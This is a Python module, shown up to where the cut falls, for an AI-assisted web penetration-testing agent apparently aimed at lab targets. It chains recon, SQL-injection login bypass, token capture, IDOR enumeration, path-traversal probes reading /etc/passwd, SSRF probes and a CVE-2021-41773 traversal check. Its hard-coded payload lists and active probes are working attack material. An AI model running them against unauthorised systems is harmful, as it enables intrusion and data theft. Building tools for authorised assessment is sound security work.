from __future__ import annotations

import ipaddress
import base64
import json
import re
import shutil
import subprocess
from dataclasses import dataclass, field
from typing import Any, Dict, List
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse
from urllib.request import Request, urlopen

from brain import analyze_with_openai, build_brain_context
from cve_research import run_cve_research
from recon import run_http_recon
from web_assessment import run_web_assessment

AUTO_WEB_FINDING_TYPES = {
    "sensitive_data_exposed",
    "sensitive_path_exposed",
    "security_header_missing",
    "technology_disclosure",
    "technology_fingerprint",
    "api_surface_discovered",
    "auth_surface_discovered",
    "api_injection_signal",
    "business_logic_surface",
    "jwt_claims_analyzed",
    "jwt_weakness_signal",
    "idor_signal",
    "authenticated_object_access",
    "sqli_deep_signal",
    "path_traversal_signal",
    "ssrf_surface_discovered",
    "ssrf_behavior_signal",
    "upload_surface_discovered",
    "admin_action_surface",
}

COMMON_API_PROBE_CANDIDATES = [
    "/api",
    "/api/",
    "/api/v1",
    "/api/users",
    "/api/user",
    "/api/login",
    "/api/auth/login",
    "/auth/login",
    "/login",
    "/graphql",
    "/swagger.json",
    "/openapi.json",
    "/rest/products/search?q=",
    "/rest/products/search?q=%27",
    "/rest/user/whoami",
    "/rest/user/login",
    "/api/Challenges",
    "/rest/admin/application-configuration",
    "/rest/languages",
    "/rest/products/1/reviews",
    "/rest/basket/1",
]

AUTH_BYPASS_CANDIDATES = [
    "/api/login",
    "/api/auth/login",
    "/auth/login",
    "/login",
    "/users/login",
    "/rest/user/login",
]

AUTH_BYPASS_PAYLOADS = [
    {"email": "' OR 1=1--", "password": "controlled-lab-test"},
    {"username": "' OR 1=1--", "password": "controlled-lab-test"},
    {"email": "admin'--", "password": "controlled-lab-test"},
]

AUTHENTICATED_PROBE_CANDIDATES = [
    "/rest/user/whoami",
    "/api/me",
    "/me",
    "/api/Users",
    "/api/users",
    "/api/user",
    "/api/profile",
    "/profile",
    "/rest/basket/1",
    "/api/BasketItems",
    "/api/Cards",
    "/api/Orders",
    "/api/Feedbacks",
    "/api/Complaints",
    "/rest/admin/application-configuration",
    "/admin",
    "/admin/",
    "/dashboard",
    "/api/Challenges",
]


@dataclass
class AutoState:
    target: str
    base_urls: List[str]
    report: Dict[str, Any]
    include_nuclei: bool = False
    allow_active: bool = False
    aggressive: bool = False
    ask_before_exploit: bool = False
    max_steps: int = 8
    steps: List[Dict[str, Any]] = field(default_factory=list)
    completed_actions: set[str] = field(default_factory=set)
    stop_reason: str = "max_steps_reached"


ACTIVE_VALIDATION_ACTIONS = {
    "auth_bypass_probe",
    "idor_probe",
    "post_access_enum",
    "sqli_deep_probe",
    "traversal_probe",
    "ssrf_probe",
    "admin_action_probe",
    "validate_admin_access",
    "validate_simulated_cve",
}

SQLI_PAYLOADS = ["'", "\"", "' OR '1'='1", "\" OR \"1\"=\"1", "1' OR '1'='1--"]
TRAVERSAL_PAYLOADS = ["../../../../etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd", "....//....//....//etc/passwd"]
SSRF_TEST_VALUES = ["http://127.0.0.1:1/", "http://localhost:1/", "file:///etc/passwd"]


def _fetch_url(url: str, timeout: int = 6) -> Dict[str, Any]:
    curl_path = shutil.which("curl")
    if curl_path:
        try:
            completed = subprocess.run(
                [
                    curl_path,
                    "-k",
                    "-sS",
                    "-L",
                    "--max-time",
                    str(timeout),
                    "--connect-timeout",
                    "2",
                    "--range",
                    "0-120000",
                    "-A",
                    "controlled-assessment-agent/auto",
                    "-w",
                    "\n%{http_code} %{url_effective}",
                    url,
                ],
                capture_output=True,
                timeout=timeout + 2,
            )
            output = completed.stdout.decode("utf-8", errors="replace")
            if completed.returncode != 0:
                reason = completed.stderr.decode("utf-8", errors="replace").strip() or f"curl_exit:{completed.returncode}"
                return {"ok": False, "url": url, "reason": reason}
            body, _, trailer = output.rpartition("\n")
            status_text, _, effective_url = trailer.partition(" ")
            status = int(status_text) if status_text.isdigit() else 0
            return {"ok": 200 <= status < 400, "status": status, "url": effective_url or url, "body_prefix": body[:1000]}
        except Exception as exc:
            return {"ok": False, "url": url, "reason": f"curl_error:{type(exc).__name__}: {exc}"}

    try:
        request = Request(url, headers={"User-Agent": "controlled-assessment-agent/auto"})
        with urlopen(request, timeout=timeout) as response:
            body = response.read(120000).decode("utf-8", errors="replace")
            return {"ok": True, "status": response.status, "url": response.geturl(), "body_prefix": body[:1000]}
    except Exception as exc:
        return {"ok": False, "url": url, "reason": f"{type(exc).__name__}: {exc}"}


def _post_json(url: str, payload: Dict[str, str], timeout: int = 5) -> Dict[str, Any]:
    curl_path = shutil.which("curl")
    body = json.dumps(payload)
    if curl_path:
        try:
            completed = subprocess.run(
                [
                    curl_path,
                    "-k",
                    "-sS",
                    "-L",
                    "--max-time",
                    str(timeout),
                    "--connect-timeout",
                    "2",
                    "-A",
                    "controlled-assessment-agent/active-lab",
                    "-H",
                    "Content-Type: application/json",
                    "-X",
                    "POST",
                    "--data-binary",
                    body,
                    "-w",
                    "\n%{http_code} %{url_effective}",
                    url,
                ],
                capture_output=True,
                timeout=timeout + 2,
            )
            output = completed.stdout.decode("utf-8", errors="replace")
            if completed.returncode != 0:
                reason = completed.stderr.decode("utf-8", errors="replace").strip() or f"curl_exit:{completed.returncode}"
                return {"ok": False, "url": url, "reason": reason}
            response_body, _, trailer = output.rpartition("\n")
            status_text, _, effective_url = trailer.partition(" ")
            status = int(status_text) if status_text.isdigit() else 0
            return {"ok": 200 <= status < 400, "status": status, "url": effective_url or url, "body_prefix": response_body[:1200]}
        except Exception as exc:
            return {"ok": False, "url": url, "reason": f"curl_error:{type(exc).__name__}: {exc}"}
    return {"ok": False, "url": url, "reason": "curl_not_available"}


def _fetch_authenticated(url: str, auth: Dict[str, Any], timeout: int = 5) -> Dict[str, Any]:
    curl_path = shutil.which("curl")
    token = str(auth.get("token") or "")
    cookie = str(auth.get("cookie") or "")
    headers = ["-H", "Accept: application/json,text/plain,*/*"]
    if token:
        headers.extend(["-H", f"Authorization: Bearer {token}"])
    if cookie:
        headers.extend(["-H", f"Cookie: {cookie}"])
    if curl_path:
        try:
            completed = subprocess.run(
                [
                    curl_path,
                    "-k",
                    "-sS",
                    "-L",
                    "--max-time",
                    str(timeout),
                    "--connect-timeout",
                    "2",
                    "--range",
                    "0-120000",
                    "-A",
                    "controlled-assessment-agent/post-access",
                    *headers,
                    "-w",
                    "\n%{http_code} %{url_effective}",
                    url,
                ],
                capture_output=True,
                timeout=timeout + 2,
            )
            output = completed.stdout.decode("utf-8", errors="replace")
            if completed.returncode != 0:
                reason = completed.stderr.decode("utf-8", errors="replace").strip() or f"curl_exit:{completed.returncode}"
                return {"ok": False, "url": url, "reason": reason}
            body, _, trailer = output.rpartition("\n")
            status_text, _, effective_url = trailer.partition(" ")
            status = int(status_text) if status_text.isdigit() else 0
            return {"ok": 200 <= status < 400, "status": status, "url": effective_url or url, "body_prefix": body[:1600]}
        except Exception as exc:
            return {"ok": False, "url": url, "reason": f"curl_error:{type(exc).__name__}: {exc}"}
    return {"ok": False, "url": url, "reason": "curl_not_available"}


def _objective(
    objective_type: str,
    source: str,
    evidence: str,
    severity: str = "info",
    reason: str | None = None,
    extra: Dict[str, Any] | None = None,
) -> Dict[str, Any]:
    item = {
        "asset_id": "auto-agent",
        "objective_type": objective_type,
        "success": True,
        "source": source,
        "evidence": evidence,
        "severity": severity,
        "reason": reason,
    }
    if extra:
        item.update(extra)
    return item


def _confirm_active_action(state: AutoState, action: Dict[str, Any]) -> bool:
    if not state.ask_before_exploit:
        return True
    name = action.get("action") or "active_validation"
    reason = action.get("reason") or "No reason supplied."
    print("\n== Confirm Active Validation ==", flush=True)
    print(f"Action: {name}", flush=True)
    print(f"Reason: {reason}", flush=True)
    answer = input("Run this active validation? [y/N] ").strip().lower()
    return answer in {"y", "yes", "s", "sim"}


def _summary(report: Dict[str, Any]) -> Dict[str, int]:
    objectives = report.get("objectives", [])
    return {
        "credentials": len([x for x in objectives if x.get("objective_type") == "credential_found" and x.get("success")]),
        "web_findings": len(
            [
                x
                for x in objectives
                if x.get("objective_type") in AUTO_WEB_FINDING_TYPES and x.get("success")
            ]
        ),
        "cves": len([x for x in objectives if x.get("objective_type") == "cve_candidate" and x.get("success")]),
        "cves_exploited": len([x for x in objectives if x.get("objective_type") == "cve_exploited" and x.get("success")]),
        "access": len([x for x in objectives if x.get("objective_type") == "access_proven" and x.get("success")]),
        "post_access": len(
            [
                x
                for x in objectives
                if x.get("objective_type")
                in {
                    "post_access_enumeration",
                    "jwt_claims_analyzed",
                    "jwt_weakness_signal",
                    "idor_signal",
                    "authenticated_object_access",
                    "admin_action_surface",
                }
                and x.get("success")
            ]
        ),
        "privilege_signals": len([x for x in objectives if x.get("objective_type") == "privilege_escalation_signal" and x.get("success")]),
    }


def _append_unique(report: Dict[str, Any], items: List[Dict[str, Any]]) -> int:
    objectives = report.setdefault("objectives", [])
    seen = {(x.get("objective_type"), x.get("source"), x.get("evidence")) for x in objectives}
    added = 0
    for item in items:
        key = (item.get("objective_type"), item.get("source"), item.get("evidence"))
        if key in seen:
            continue
        objectives.append(item)
        seen.add(key)
        added += 1
    report.setdefault("summary", {}).update(_summary(report))
    return added


def _discovered_paths(report: Dict[str, Any]) -> List[str]:
    runtime = report.get("runtime_context") or {}
    http = runtime.get("http") or {}
    return list(http.get("discovered_paths") or [])


def _has_path(report: Dict[str, Any], token: str) -> bool:
    return any(token in path.lower() for path in _discovered_paths(report))


def _has_objective(report: Dict[str, Any], objective_type: str) -> bool:
    return any(item.get("objective_type") == objective_type and item.get("success") for item in report.get("objectives", []))


def _api_paths(report: Dict[str, Any]) -> List[str]:
    paths: List[str] = []
    for path in _discovered_paths(report):
        lower_path = path.lower()
        if any(token in lower_path for token in ("/api/", "/rest/", "graphql", "swagger", "openapi")):
            paths.append(path)
    return paths


def _has_spa_or_script_surface(report: Dict[str, Any]) -> bool:
    runtime = report.get("runtime_context") or {}
    http = runtime.get("http") or {}
    haystack = " ".join(
        [
            str(page.get("title") or "")
            for page in http.get("pages") or []
        ]
        + _discovered_paths(report)
    ).lower()
    return (
        "juice shop" in haystack
        or "swagger" in haystack
        or "openapi" in haystack
        or any(path.lower().endswith(".js") for path in _discovered_paths(report))
        or ("main." in haystack and ".js" in haystack)
        or ("runtime." in haystack and ".js" in haystack)
    )


def _target_is_private_or_local(target: str, base_urls: List[str]) -> bool:
    candidates = [target, *base_urls]
    for candidate in candidates:
        parsed = urlparse(candidate if "://" in candidate else f"//{candidate}")
        host = parsed.hostname or candidate.split("/", 1)[0].split(":", 1)[0]
        if host in {"localhost", "127.0.0.1", "::1"}:
            return True
        try:
            ip = ipaddress.ip_address(host)
        except ValueError:
            continue
        if ip.is_private or ip.is_loopback or ip.is_link_local:
            return True
    return False


def _looks_like_json(body: str) -> bool:
    text = body.strip()
    if not text or text[0] not in "[{":
        return False
    try:
        json.loads(text)
        return True
    except json.JSONDecodeError:
        return False


def _sql_error_seen(body: str) -> bool:
    return bool(re.search(r"sql|sqlite|syntax error|database error|sequelize|mysql|postgres|ora-", body, re.I))


def _auth_success_seen(body: str) -> bool:
    lower = body.lower()
    if not body.strip():
        return False
    success_tokens = (
        "authentication",
        "authenticated",
        "token",
        "jwt",
        "bearer",
        "session",
        "user",
        "role",
        "admin",
    )
    failure_tokens = (
        "invalid",
        "incorrect",
        "unauthorized",
        "forbidden",
        "failed",
        "denied",
        "missing",
    )
    return any(token in lower for token in success_tokens) and not any(token in lower for token in failure_tokens)


def _redacted_payload_name(payload: Dict[str, str]) -> str:
    return ",".join(sorted(payload.keys()))


def _extract_auth_material(body: str, source: str) -> Dict[str, Any] | None:
    try:
        parsed = json.loads(body)
    except json.JSONDecodeError:
        return None

    token = None
    user_hint = None

    def walk(value: Any) -> None:
        nonlocal token, user_hint
        if isinstance(value, dict):
            for key, item in value.items():
                lower_key = str(key).lower()
                if token is None and lower_key in {"token", "jwt", "access_token", "id_token", "bearer"} and isinstance(item, str):
                    token = item
                if user_hint is None and lower_key in {"email", "username", "user", "role"} and isinstance(item, (str, int)):
                    user_hint = str(item)
                walk(item)
        elif isinstance(value, list):
            for item in value[:10]:
                walk(item)

    walk(parsed)
    if not token:
        return None
    return {
        "type": "bearer",
        "token": token,
        "source": source,
        "user_hint": user_hint,
        "token_preview": f"{token[:8]}...{token[-6:]}" if len(token) > 16 else "[short-token]",
    }


def _store_auth_material(report: Dict[str, Any], material: Dict[str, Any]) -> None:
    runtime = report.setdefault("runtime_context", {})
    auth_items = runtime.setdefault("auth_material", [])
    key = (material.get("type"), material.get("source"), material.get("token_preview"))
    existing = {(item.get("type"), item.get("source"), item.get("token_preview")) for item in auth_items}
    if key not in existing:
        auth_items.append(material)


def _auth_material(report: Dict[str, Any]) -> List[Dict[str, Any]]:
    runtime = report.get("runtime_context") or {}
    return list(runtime.get("auth_material") or [])


def _decode_jwt_payload(token: str) -> Dict[str, Any] | None:
    parts = token.split(".")
    if len(parts) < 2:
        return None
    payload = parts[1]
    padded = payload + "=" * (-len(payload) % 4)
    try:
        raw = base64.urlsafe_b64decode(padded.encode("ascii"))
        parsed = json.loads(raw.decode("utf-8", errors="replace"))
    except Exception:
        return None
    return parsed if isinstance(parsed, dict) else None


def _jwt_claim_signal(claims: Dict[str, Any]) -> str:
    interesting = []
    for key in ("sub", "id", "uid", "email", "username", "role", "roles", "scope", "scopes", "permissions", "admin", "exp"):
        if key in claims:
            interesting.append(key)
    return ",".join(interesting[:8]) or "jwt_payload_decoded"


def _post_access_paths(report: Dict[str, Any]) -> List[str]:
    paths: List[str] = []
    for path in [*AUTHENTICATED_PROBE_CANDIDATES, *_api_paths(report), *_discovered_paths(report)]:
        lower = path.lower()
        if any(token in lower for token in ("login", "auth")) and not any(token in lower for token in ("whoami", "/me", "profile")):
            continue
        if any(token in lower for token in ("language", "languages", "asset", "static", ".js", ".css")):
            continue
        if any(token in lower for token in ("api", "rest", "admin", "user", "me", "profile", "dashboard", "basket", "order")) and path not in paths:
            paths.append(path)
    return paths[:16]


def _post_access_signal(body: str, path: str) -> str | None:
    lower = body.lower()
    lower_path = path.lower()
    if not body.strip():
        return None
    if any(token in lower_path for token in ("language", "languages")):
        return None
    high_value_tokens = ("email", "username", "role", "permission", "token", "basket", "order", "card", "address", "admin")
    if any(token in lower for token in high_value_tokens):
        if any(token in lower_path for token in ("admin", "privilege", "role", "permission")) or "admin" in lower:
            return "authenticated_admin_or_privilege_context"
        if any(token in lower_path for token in ("basket", "order", "checkout", "coupon", "payment")):
            return "authenticated_business_object_context"
        return "authenticated_user_context"
    return None


def _idor_candidate_urls(report: Dict[str, Any], base_url: str) -> List[str]:
    candidates: List[str] = []
    templates = [
        "/api/users/{id}",
        "/api/Users/{id}",
        "/api/user/{id}",
        "/rest/user/{id}",
        "/rest/basket/{id}",
        "/api/Baskets/{id}",
        "/api/BasketItems/{id}",
        "/api/Orders/{id}",
        "/api/Cards/{id}",
        "/api/Feedbacks/{id}",
        "/api/Complaints/{id}",
    ]
    for template in templates:
        for object_id in (1, 2, 3, 4, 5):
            url = urljoin(base_url.rstrip("/") + "/", template.format(id=object_id).lstrip("/"))
            if url not in candidates:
                candidates.append(url)

    for path in [*_api_paths(report), *_discovered_paths(report)]:
        if re.search(r"/\d+(?:[/?#]|$)", path):
            for object_id in (1, 2, 3, 4, 5):
                mutated = re.sub(r"/\d+(?=([/?#]|$))", f"/{object_id}", path, count=1)
                url = urljoin(base_url.rstrip("/") + "/", mutated.lstrip("/"))
                if url not in candidates:
                    candidates.append(url)
    return candidates[:30]


def _idor_signal(body: str, url: str) -> str | None:
    lower = body.lower()
    lower_url = url.lower()
    if not body.strip():
        return None
    if any(token in lower_url for token in ("language", "static", "asset")):
        return None
    if any(token in lower for token in ("email", "username", "role", "permission", "address", "card", "order", "basket", "user")):
        if any(token in lower for token in ("role", "permission", "admin")):
            return "idor_privileged_object_access"
        if any(token in lower_url for token in ("basket", "order", "card")):
            return "idor_business_object_access"
        return "idor_user_object_access"
    return None


def _paths_with_query(report: Dict[str, Any]) -> List[str]:
    return [path for path in _discovered_paths(report) if urlparse(path).query]


def _mutate_query_url(base_url: str, path: str, param: str, value: str) -> str:
    parsed = urlparse(path)
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    query[param] = value
    mutated = parsed._replace(query=urlencode(query, doseq=True))
    return urljoin(base_url.rstrip("/") + "/", urlunparse(mutated).lstrip("/"))


def _candidate_param_urls(report: Dict[str, Any], base_url: str, param_names: List[str], payloads: List[str]) -> List[str]:
    urls: List[str] = []
    parameterized_paths = _paths_with_query(report)
    fallback_paths = [
        "/search",
        "/api/search",
        "/rest/products/search",
        "/download",
        "/file",
        "/api/file",
        "/redirect",
        "/fetch",
        "/proxy",
        "/import",
        "/upload",
    ]
    for path in parameterized_paths:
        parsed = urlparse(path)
        existing_params = [name for name, _ in parse_qsl(parsed.query, keep_blank_values=True)]
        for param in existing_params[:4]:
            for payload in payloads[:3]:
                url = _mutate_query_url(base_url, path, param, payload)
                if url not in urls:
                    urls.append(url)
    for path in fallback_paths:
        for param in param_names[:4]:
            for payload in payloads[:2]:
                url = urljoin(base_url.rstrip("/") + "/", path.lstrip("/"))
                url = f"{url}?{urlencode({param: payload})}"
                if url not in urls:
                    urls.append(url)
    return urls[:40]


def _traversal_seen(body: str) -> bool:
    lower = body.lower()
    return "root:x:0:0:" in lower or "[boot loader]" in lower or "daemon:x:" in lower or "simulated cve" in lower


def _ssrf_behavior_seen(body: str) -> bool:
    lower = body.lower()
    return any(
        token in lower
        for token in (
            "connection refused",
            "econnrefused",
            "connect econn",
            "failed to connect",
            "no route to host",
            "network is unreachable",
            "invalid protocol",
            "unsupported protocol",
            "curl",
        )
    )


def _surface_paths(report: Dict[str, Any], tokens: tuple[str, ...]) -> List[str]:
    paths: List[str] = []
    for path in _discovered_paths(report):
        lower = path.lower()
        if any(token in lower for token in tokens) and path not in paths:
            paths.append(path)
    return paths


def _admin_action_paths(report: Dict[str, Any]) -> List[str]:
    action_tokens = ("admin", "delete", "create", "update", "config", "debug", "manage", "role", "permission")
    paths = _surface_paths(report, action_tokens)
    for fallback in ("/admin", "/admin/", "/api/admin", "/api/users", "/api/Users", "/rest/admin/application-configuration"):
        if fallback not in paths:
            paths.append(fallback)
    return paths[:16]


def _credential_usernames(report: Dict[str, Any]) -> List[str]:
    usernames: List[str] = []
    for item in report.get("objectives", []):
        if item.get("objective_type") != "credential_found" or not item.get("success"):
            continue
        evidence = str(item.get("evidence") or "")
        if ":" in evidence:
            username = evidence.split(":", 1)[0].strip()
            if username and username not in usernames:
                usernames.append(username)
    return usernames


def choose_next_action(state: AutoState) -> Dict[str, Any]:
    report = state.report
    paths = _discovered_paths(report)

    if "http_recon" not in state.completed_actions:
        return {"action": "http_recon", "reason": "Map links, robots, sitemap, comments, and path references."}
    if "web_exposure_checks" not in state.completed_actions:
        return {"action": "web_exposure_checks", "reason": "Classify exposed paths discovered during recon."}
    if "cve_research" not in state.completed_actions:
        return {"action": "cve_research", "reason": "Research CVEs from service and web fingerprints."}
    if _has_path(report, "/vulnerable") and not _has_objective(report, "cve_exploited") and "validate_simulated_cve" not in state.completed_actions:
        return {"action": "validate_simulated_cve", "reason": "A CVE lab surface was discovered and can be safely validated."}
    if _has_objective(report, "credential_found") and "credential_artifact_review" not in state.completed_actions:
        return {"action": "credential_artifact_review", "reason": "Credentials were found; assess impact and possible reuse surfaces."}
    if _has_objective(report, "credential_found") and not _has_objective(report, "access_proven") and "validate_admin_access" not in state.completed_actions:
        return {"action": "validate_admin_access", "reason": "Validate exposed credentials against safe controlled access proof endpoints."}
    if _has_objective(report, "access_proven") and "post_access_enum" not in state.completed_actions:
        return {"action": "post_access_enum", "reason": "Access was proven; reuse session material for authenticated enumeration."}
    if _auth_material(report) and "jwt_analysis" not in state.completed_actions:
        return {"action": "jwt_analysis", "reason": "Analyze captured session token claims for role, scope, and identity context."}
    if state.allow_active and _auth_material(report) and "idor_probe" not in state.completed_actions:
        return {"action": "idor_probe", "reason": "Authorized aggressive mode: mutate object identifiers with the authenticated session to look for IDOR/data exposure."}
    if (_api_paths(report) or (state.allow_active and _has_spa_or_script_surface(report))) and "api_surface_probe" not in state.completed_actions:
        return {"action": "api_surface_probe", "reason": "Validate discovered REST/API surfaces and look for safe error signals."}
    if state.allow_active and "auth_bypass_probe" not in state.completed_actions:
        auth_paths = []
        for path in [*_api_paths(report), *_discovered_paths(report), *AUTH_BYPASS_CANDIDATES]:
            if any(token in path.lower() for token in ("login", "auth", "session")) and path not in auth_paths:
                auth_paths.append(path)
        if auth_paths:
            return {
                "action": "auth_bypass_probe",
                "paths": auth_paths[:8],
                "reason": "Authorized aggressive mode: try bounded SQLi-style auth bypass probes against login/auth endpoints.",
            }
    if state.allow_active and "sqli_deep_probe" not in state.completed_actions:
        return {"action": "sqli_deep_probe", "reason": "Authorized aggressive mode: test discovered and common parameters for SQL/database error signals."}
    if state.allow_active and "traversal_probe" not in state.completed_actions:
        return {"action": "traversal_probe", "reason": "Authorized aggressive mode: test file/path parameters for traversal/LFI proof."}
    if state.allow_active and "ssrf_probe" not in state.completed_actions:
        return {"action": "ssrf_probe", "reason": "Authorized aggressive mode: probe URL-like sinks for SSRF behavior."}
    if state.allow_active and "upload_surface_probe" not in state.completed_actions:
        return {"action": "upload_surface_probe", "reason": "Map upload/import surfaces for follow-up exploitation."}
    if state.allow_active and _auth_material(report) and "admin_action_probe" not in state.completed_actions:
        return {"action": "admin_action_probe", "reason": "Use authenticated session to map non-destructive admin/action surfaces."}
    if paths and "targeted_fetch" not in state.completed_actions:
        interesting = [
            p for p in paths if any(t in p.lower() for t in ("backup", "debug", "internal", "admin", "vulnerable", "/api/", "/rest/"))
        ]
        return {"action": "targeted_fetch", "paths": interesting[:8], "reason": "Fetch high-signal paths to collect proof snippets."}
    return {"action": "summarize_and_stop", "reason": "No additional high-value action remains within current modules."}


def _run_action(state: AutoState, action: Dict[str, Any]) -> Dict[str, Any]:
    name = action.get("action")
    before = _summary(state.report)
    result: Dict[str, Any] = {"action": name, "reason": action.get("reason"), "status": "ok", "added": 0}

    if name in ACTIVE_VALIDATION_ACTIONS and not _confirm_active_action(state, action):
        result["status"] = "skipped"
        result["reason"] = "operator_declined_active_validation"
        state.completed_actions.add(str(name))
        result["before"] = before
        result["after"] = _summary(state.report)
        state.steps.append(result)
        return result

    if name == "http_recon":
        http = run_http_recon(state.base_urls)
        state.report.setdefault("runtime_context", {})["http"] = http
        result["pages"] = len(http.get("pages") or [])
        result["paths"] = len(http.get("discovered_paths") or [])

    elif name == "web_exposure_checks":
        findings = run_web_assessment(state.base_urls, state.target, include_nuclei=state.include_nuclei, extra_paths=_discovered_paths(state.report))
        result["added"] = _append_unique(state.report, findings)

    elif name == "cve_research":
        findings = run_cve_research(state.report)
        result["added"] = _append_unique(state.report, findings)

    elif name == "validate_simulated_cve":
        checks = []
        for base_url in state.base_urls:
            checks.append(urljoin(base_url.rstrip("/") + "/", "vulnerable/cve-2021-41773-proof.txt"))
            checks.append(urljoin(base_url.rstrip("/") + "/", "vulnerable/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"))
        proof_items = []
        for url in checks:
            fetched = _fetch_url(url)
            if fetched.get("ok") and "SIMULATED CVE-2021-41773 PROOF" in fetched.get("body_prefix", ""):
                proof_items.append(
                    _objective(
                        "cve_exploited",
                        url,
                        "simulated_cve_2021_41773_path_traversal_proof",
                        severity="high",
                        reason="Controlled lab proof returned fake passwd-like data.",
                        extra={"cve": "CVE-2021-41773"},
                    )
                )
                break
        result["added"] = _append_unique(state.report, proof_items)
        if not proof_items:
            result["status"] = "miss"

    elif name == "credential_artifact_review":
        credentials = [x for x in state.report.get("objectives", []) if x.get("objective_type") == "credential_found" and x.get("success")]
        admin_paths = [p for p in _discovered_paths(state.report) if "admin" in p.lower()]
        items = []
        if credentials and admin_paths:
            items.append(
                _objective(
                    "access_hypothesis",
                    admin_paths[0],
                    "exposed_credentials_correlate_with_admin_surface",
                    severity="high",
                    reason="Credentials and an admin surface were both discovered; validation requires an auth-capable module or safe form probe.",
                )
            )
        result["added"] = _append_unique(state.report, items)
        if not items:
            result["status"] = "miss"

    elif name == "validate_admin_access":
        usernames = _credential_usernames(state.report)
        checks = []
        for base_url in state.base_urls:
            checks.append(urljoin(base_url.rstrip("/") + "/", "admin/session-proof.json"))
        proof_items = []
        for url in checks:
            fetched = _fetch_url(url)
            body = fetched.get("body_prefix", "")
            if fetched.get("ok") and "controlled_admin_access" in body:
                username = usernames[0] if usernames else "exposed_credential"
                proof_items.append(
                    _objective(
                        "access_proven",
                        url,
                        f"controlled_admin_access:{username}",
                        severity="high",
                        reason="Controlled lab endpoint confirms the exposed credential maps to an admin-like session proof.",
                    )
                )
                break
        result["added"] = _append_unique(state.report, proof_items)
        if not proof_items:
            result["status"] = "miss"

    elif name == "post_access_enum":
        items = []
        seen_sources = set()
        for auth in _auth_material(state.report)[:2]:
            for path in _post_access_paths(state.report):
                for base_url in state.base_urls[:1]:
                    url = urljoin(base_url.rstrip("/") + "/", path.lstrip("/"))
                    fetched = _fetch_authenticated(url, auth, timeout=4)
                    status = int(fetched.get("status") or 0)
                    body = fetched.get("body_prefix") or ""
                    signal = _post_access_signal(body, path) if 200 <= status < 400 else None
                    if not signal:
                        continue
                    source = fetched.get("url") or url
                    if source in seen_sources:
                        continue
                    seen_sources.add(source)
                    objective_type = "post_access_enumeration"
                    severity = "medium"
                    reason = "Authenticated session reached user or application data after access proof."
                    if "privilege" in signal or "admin" in signal:
                        objective_type = "privilege_escalation_signal"
                        severity = "high"
                        reason = "Authenticated session reached admin/privilege-looking context after access proof."
                    items.append(
                        _objective(
                            objective_type,
                            source,
                            signal,
                            severity=severity,
                            reason=reason,
                        )
                    )
                if len(items) >= 6:
                    break
            if len(items) >= 6:
                break
        for base_url in state.base_urls:
            status_url = urljoin(base_url.rstrip("/") + "/", "admin/api/status.json")
            fetched = _fetch_url(status_url)
            if fetched.get("ok") and "controlled_post_access_enumeration" in fetched.get("body_prefix", ""):
                items.append(
                    _objective(
                        "post_access_enumeration",
                        status_url,
                        "controlled_post_access_enumeration",
                        severity="medium",
                        reason="Controlled admin API exposed post-access service context.",
                    )
                )
                break
        for base_url in state.base_urls:
            privileges_url = urljoin(base_url.rstrip("/") + "/", "admin/api/privileges.json")
            fetched = _fetch_url(privileges_url)
            body = fetched.get("body_prefix", "")
            if fetched.get("ok") and "privilege_signal" in body:
                evidence = "admin_api_secret_read_scope" if "admin_api_secret_read_scope" in body else "admin_api_privilege_signal"
                items.append(
                    _objective(
                        "privilege_escalation_signal",
                        privileges_url,
                        evidence,
                        severity="high",
                        reason="Controlled admin API exposed a privilege/scope signal after access proof.",
                    )
                )
                break
        result["added"] = _append_unique(state.report, items)
        if not items:
            result["status"] = "miss"

    elif name == "jwt_analysis":
        items = []
        for auth in _auth_material(state.report):
            token = str(auth.get("token") or "")
            claims = _decode_jwt_payload(token)
            if not claims:
                continue
            signal = _jwt_claim_signal(claims)
            severity = "medium"
            reason = "Authenticated token payload exposes useful identity/session claims."
            if any(key in claims for key in ("role", "roles", "scope", "scopes", "permissions", "admin")):
                severity = "high"
                reason = "Authenticated token payload exposes role/scope/permission claims useful for privilege analysis."
            items.append(
                _objective(
                    "jwt_claims_analyzed",
                    str(auth.get("source") or "session_token"),
                    signal,
                    severity=severity,
                    reason=reason,
                )
            )
            alg = token.split(".", 1)[0]
            header = None
            try:
                padded_header = alg + "=" * (-len(alg) % 4)
                header = json.loads(base64.urlsafe_b64decode(padded_header.encode("ascii")).decode("utf-8", errors="replace"))
            except Exception:
                header = None
            if isinstance(header, dict) and str(header.get("alg", "")).lower() in {"none", "null"}:
                items.append(
                    _objective(
                        "jwt_weakness_signal",
                        str(auth.get("source") or "session_token"),
                        "jwt_alg_none",
                        severity="high",
                        reason="JWT header uses none/null algorithm; validate signature enforcement.",
                    )
                )
            if "exp" not in claims:
                items.append(
                    _objective(
                        "jwt_weakness_signal",
                        str(auth.get("source") or "session_token"),
                        "jwt_missing_exp",
                        severity="medium",
                        reason="JWT/session token payload does not expose an exp claim; review token lifetime enforcement.",
                    )
                )
            break
        result["added"] = _append_unique(state.report, items)
        if not items:
            result["status"] = "miss"

    elif name == "idor_probe":
        if not state.allow_active:
            result["status"] = "blocked"
            result["reason"] = "IDOR probes require --aggressive or active validation."
        else:
            items = []
            seen_sources = set()
            for auth in _auth_material(state.report)[:2]:
                for base_url in state.base_urls[:1]:
                    for url in _idor_candidate_urls(state.report, base_url):
                        fetched = _fetch_authenticated(url, auth, timeout=4)
                        status = int(fetched.get("status") or 0)
                        body = fetched.get("body_prefix") or ""
                        signal = _idor_signal(body, fetched.get("url") or url) if 200 <= status < 400 else None
                        if not signal:
                            continue
                        source = fetched.get("url") or url
                        if source in seen_sources:
                            continue
                        seen_sources.add(source)
                        objective_type = "authenticated_object_access"
                        severity = "medium"
                        reason = "Authenticated session could read object-scoped data using guessed or mutated identifiers."
                        if "idor_" in signal:
                            objective_type = "idor_signal"
                            severity = "high"
                            reason = "Authenticated session reached object-scoped data via guessed or mutated identifiers; review authorization boundaries."
                        items.append(_objective(objective_type, source, signal, severity=severity, reason=reason))
                        if len(items) >= 6:
                            break
                    if len(items) >= 6:
                        break
                if len(items) >= 6:
                    break
            result["added"] = _append_unique(state.report, items)
            if not items:
                result["status"] = "miss"

    elif name == "sqli_deep_probe":
        items = []
        for base_url in state.base_urls[:1]:
            urls = _candidate_param_urls(state.report, base_url, ["q", "search", "id", "user", "email"], SQLI_PAYLOADS)
            for url in urls:
                fetched = _fetch_url(url, timeout=4)
                status = int(fetched.get("status") or 0)
                body = fetched.get("body_prefix") or ""
